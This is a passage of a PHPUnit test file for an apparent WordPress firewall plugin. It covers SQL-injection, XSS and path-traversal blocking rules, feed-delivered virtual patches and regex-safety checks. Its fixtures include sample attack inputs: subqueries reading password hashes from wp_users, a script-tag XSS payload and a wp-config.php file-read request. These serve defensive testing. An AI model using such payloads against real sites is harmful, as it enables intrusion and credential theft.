	 * @dataProvider schema_reads
	 */
	public function test_schema_rule_finds_password_reads( string $value ): void {
		$this->assertSame( 'base-sqli-schema', $this->blocked_by( $this->request( array(), array( 'q' => $value ) ) ) );
	}

	public function schema_reads(): array {
		return array(
			array( '(select user_login from wp_users where user_pass like 0x24)' ),
			array( '(select a from (select b from wp_users where user_pass is not null) t)' ),
			array( 'select x from posts, users u where u.user_pass > 1' ),
			array( 'select 1, (select 2) from users order by user_pass' ),
		);
	}

	public function test_generic_rules_skip_logged_in_users(): void {
		$request = $this->request( array(), array( 'content' => '<script>alert(1)</script>' ) );
		$this->assertSame( 'base-xss-body', $this->blocked_by( $request, true ) );
		$this->assertNull( $this->blocked_by( $request, false ) );
	}

	public function test_login_cookie_or_credentials_mark_the_request(): void {
		$this->assertFalse( $this->request()['auth'] );
		$this->assertTrue( $this->request( array(), array(), array(), array( 'wordpress_logged_in_abc' => 'x' ) )['auth'] );
		$this->assertTrue( $this->request( array(), array(), array( 'HTTP_AUTHORIZATION' => 'Basic eDp5' ) )['auth'] );
	}

	public function test_password_fields_are_never_read(): void {
		foreach ( array( 'pwd', 'pass1', 'pass2', 'password', 'user_pass', 'post_password', 'account_password', 'password_1', 'password_current', 'new_password', 'passphrase' ) as $name ) {
			$this->assertTrue( Snapshot::secret( $name ), $name );
		}
		foreach ( array( 'bypass', 'compass', 'passage', 'content', 'pass_through_mode', 'passport_number' ) as $name ) {
			$this->assertFalse( Snapshot::secret( $name ), $name );
		}
	}

	private function feed_rule( array $body, array $over = array() ): array {
		return array_merge(
			array(
				'id'        => 'fw-2027-0001',
				'kind'      => 'firewall',
				'title'     => 'Some plugin: unauthenticated file read',
				'added'     => '2027-01-01',
				'exploited' => false,
				'body'      => $body,
			),
			$over
		);
	}

	public function test_virtual_patch_matches_only_its_endpoint(): void {
		$rule = Rule::compile(
			$this->feed_rule(
				array(
					'users'   => 'all',
					'where'   => array(
						'methods' => array( 'POST' ),
						'path'    => '/wp-admin/admin-ajax\.php$',
						'params'  => array( 'action' => '^acme_download$' ),
					),
					'targets' => array( 'param:file' ),
					'pattern' => '\.php$|\.\.',
				),
				array( 'exploited' => true )
			),
			'feed'
		);
		$this->assertNotNull( $rule );
		$hit = $this->request( array(), array( 'action' => 'acme_download', 'file' => 'wp-config.php' ), array( 'REQUEST_URI' => '/blog/wp-admin/admin-ajax.php' ) );
		$this->assertSame( 'fw-2027-0001', Engine::check( $hit, array( $rule ), false, 1800000000 )['block']['rule'] );

		$other_action = $this->request( array(), array( 'action' => 'other', 'file' => 'wp-config.php' ), array( 'REQUEST_URI' => '/wp-admin/admin-ajax.php' ) );
		$safe_file    = $this->request( array(), array( 'action' => 'acme_download', 'file' => 'report.pdf' ), array( 'REQUEST_URI' => '/wp-admin/admin-ajax.php' ) );
		$get          = $this->request( array( 'action' => 'acme_download', 'file' => 'x.php' ), array(), array( 'REQUEST_URI' => '/wp-admin/admin-ajax.php' ) );
		foreach ( array( $other_action, $safe_file, $get ) as $request ) {
			$this->assertNull( Engine::check( $request, array( $rule ), false, 1800000000 )['block'] );
		}
	}

	public function test_new_feed_rules_only_log_for_a_week_unless_exploited(): void {
		$body    = array(
			'targets' => array( 'query' ),
			'pattern' => 'evil',
		);
		$added   = strtotime( '2027-01-01T00:00:00Z' );
		$request = $this->request( array( 'q' => 'evil' ) );

		$rule   = Rule::compile( $this->feed_rule( $body ), 'feed' );
		$result = Engine::check( $request, array( $rule ), true, $added + 3 * 86400 );
		$this->assertNull( $result['block'] );
		$this->assertSame( 'fw-2027-0001', $result['log'][0]['rule'] );
		$this->assertSame( 'fw-2027-0001', Engine::check( $request, array( $rule ), true, $added + 8 * 86400 )['block']['rule'] );

		$urgent = Rule::compile( $this->feed_rule( $body, array( 'exploited' => true ) ), 'feed' );
		$this->assertSame( 'fw-2027-0001', Engine::check( $request, array( $urgent ), true, $added + 60 )['block']['rule'] );
	}

	public function test_log_action_never_blocks(): void {
		$rule   = Rule::compile( $this->feed_rule( array( 'action' => 'log', 'targets' => array( 'query' ), 'pattern' => 'evil' ), array( 'exploited' => true ) ), 'feed' );
		$result = Engine::check( $this->request( array( 'q' => 'evil' ) ), array( $rule ), true, 1800000000 );
		$this->assertNull( $result['block'] );
		$this->assertCount( 1, $result['log'] );
	}

	/**
	 * @dataProvider bad_rules
	 */
	public function test_bad_rules_are_refused( array $rule ): void {
		$this->assertNull( Rule::compile( $rule, 'feed' ) );
	}

	public function bad_rules(): array {
		$base = array(
			'id'        => 'fw-2027-0002',
			'kind'      => 'firewall',
			'added'     => '2027-01-01',
			'exploited' => false,
		);
		$with = static function ( array $body, array $over = array() ) use ( $base ) {
			return array( array_merge( $base, array( 'body' => $body ), $over ) );
		};
		return array(
			'e modifier'          => $with( array( 'targets' => array( 'query' ), 'pattern' => 'x', 'flags' => 'e' ) ),
			'backtick delimiter'  => $with( array( 'targets' => array( 'query' ), 'pattern' => 'a`e' ) ),
			'broken regex'        => $with( array( 'targets' => array( 'query' ), 'pattern' => '(unclosed' ) ),
			'unknown target'      => $with( array( 'targets' => array( 'nowhere' ), 'pattern' => 'x' ) ),
			'pattern no targets'  => $with( array( 'pattern' => 'x' ) ),
			'matches everything'  => $with( array() ),
			'unknown transform'   => $with( array( 'targets' => array( 'query' ), 'pattern' => 'x', 'transforms' => array( 'rot13' ) ) ),
			'unknown method'      => $with( array( 'where' => array( 'methods' => array( 'BREW' ) ) ) ),
			'bad action'          => $with( array( 'action' => 'redirect', 'targets' => array( 'query' ), 'pattern' => 'x' ) ),
			'bad param name'      => $with( array( 'targets' => array( 'param:a b' ), 'pattern' => 'x' ) ),
			'no added date'       => $with( array( 'targets' => array( 'query' ), 'pattern' => 'x' ), array( 'added' => null ) ),
			'bad id'              => $with( array( 'targets' => array( 'query' ), 'pattern' => 'x' ), array( 'id' => '../x' ) ),
			'huge pattern'        => $with( array( 'targets' => array( 'query' ), 'pattern' => str_repeat( 'a', 2001 ) ) ),
		);
	}

	public function test_a_runaway_pattern_is_skipped_not_blocked(): void {
		$rule   = Rule::compile( $this->feed_rule( array( 'targets' => array( 'query' ), 'pattern' => '(a+)+$' ), array( 'exploited' => true ) ), 'feed' );
		$result = Engine::check( $this->request( array( 'q' => str_repeat( 'a', 40 ) . 'b' ) ), array( $rule ), true, 1800000000 );
		$this->assertNull( $result['block'] );
		$this->assertSame( array( 'fw-2027-0001' ), $result['errors'] );
		$this->assertSame( '1000000', ini_get( 'pcre.backtrack_limit' ) );
	}

	public function test_a_runaway_value_does_not_switch_the_rule_off_for_other_values(): void {
		$rule   = Rule::compile( $this->feed_rule( array( 'targets' => array( 'query' ), 'pattern' => '(a+)+$|evil' ), array( 'exploited' => true ) ), 'feed' );
		$result = Engine::check( $this->request( array( 'pad' => str_repeat( 'a', 40 ) . 'b', 'q' => 'evil' ) ), array( $rule ), true, 1800000000 );
		$this->assertSame( 'fw-2027-0001', $result['block']['rule'] );
		$this->assertSame( 'query', $result['block']['target'] );
		$this->assertSame( 'q', $result['block']['name'] );
	}

	public function test_free_and_pro_trust_the_same_keys(): void {
		if ( ! class_exists( '\\SWPH\\Pro\\Rules\\Keys' ) ) {
			$this->markTestSkipped( 'The Pro add-on is not in this repository.' );
		}
		$this->assertSame( \SWPH\Pro\Rules\Keys::PRODUCTION, Keys::PRODUCTION );
		$this->assertSame( \SWPH\Pro\Rules\Feed::PREFIX, \SWPH\Rules\Feed::PREFIX );
	}
}
